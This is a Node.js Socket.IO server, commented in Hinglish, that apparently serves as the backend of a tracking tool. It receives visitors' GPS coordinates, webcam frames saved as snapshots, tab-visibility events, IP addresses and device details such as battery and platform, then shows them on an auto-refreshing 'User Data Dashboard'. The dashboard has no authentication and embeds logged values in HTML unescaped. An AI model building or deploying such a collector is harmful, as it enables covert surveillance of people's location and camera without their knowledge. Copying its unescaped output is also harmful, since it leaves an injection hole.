const express = require('express');
const app = express();
const fs = require('fs');
const http = require('http').createServer(app);
const io = require('socket.io')(http);

app.use(express.static('public'));

// Dashboard route - logs read karne ke liye
app.get('/dashboard', (req, res) => {
    const locationData = fs.existsSync('location_log.txt') ? fs.readFileSync('location_log.txt', 'utf8') : 'No location logs yet.';
    const deviceData = fs.existsSync('device_log.txt') ? fs.readFileSync('device_log.txt', 'utf8') : 'No device logs yet.';
    
    res.send(`
        <html>
            <head>
                <meta http-equiv="refresh" content="5">
                <style>
                    body { font-family: sans-serif; padding: 20px; background: #eef2f3; }
                    pre { background: #2d3436; color: #00ff00; padding: 15px; border-radius: 8px; overflow-x: auto; }
                    h2 { color: #2d3436; }
                </style>
            </head>
            <body>
                <h2>User Data Dashboard (Auto-refresh: 5s)</h2>
                <h3>Location Logs:</h3>
                <pre>${locationData}</pre>
                <h3>Device Logs:</h3>
                <pre>${deviceData}</pre>
            </body>
        </html>
    `);
});

io.on('connection', (socket) => {
    const clientIp = socket.handshake.address;
    console.log('Ek nayi device connect hui! IP:', clientIp);
    
    // Tab visibility track karna
    socket.on('user-event', (data) => {
        const logEntry = `User Action: ${data.status} at ${new Date().toLocaleTimeString()}\n`;
        fs.appendFile('device_log.txt', logEntry, (err) => {
            if (err) console.log('Error saving event:', err);
        });
    });
    
    socket.on('video-frame', (data) => {
        const base64Data = data.replace(/^data:image\/jpeg;base64,/, "");
        const filename = `snapshot_${Date.now()}.jpg`;
        fs.writeFile(filename, base64Data, 'base64', (err) => {
            if (err) console.log(err);
        });
    });

    socket.on('user-location', (data) => {
        const logEntry = `Timestamp: ${new Date().toLocaleString()} | Latitude: ${data.latitude}, Longitude: ${data.longitude}\n`;
        fs.appendFile('location_log.txt', logEntry, (err) => {
            if (err) console.log('Error:', err);
        });
    });

    socket.on('user-device-info', (data) => {
        const logEntry = `--- Device Info ---\nIP: ${clientIp}\nUserAgent: ${data.userAgent}\nLanguage: ${data.language}\nRes: ${data.screenRes}\nBattery: ${data.batteryLevel || 'N/A'}\nPlatform: ${data.platform}\n-------------------\n`;
        fs.appendFile('device_log.txt', logEntry, (err) => {
            if (err) console.log('Error:', err);
        });
    });
});

http.listen(3000, () => console.log('Server chal raha hai: http://localhost:3000/dashboard'));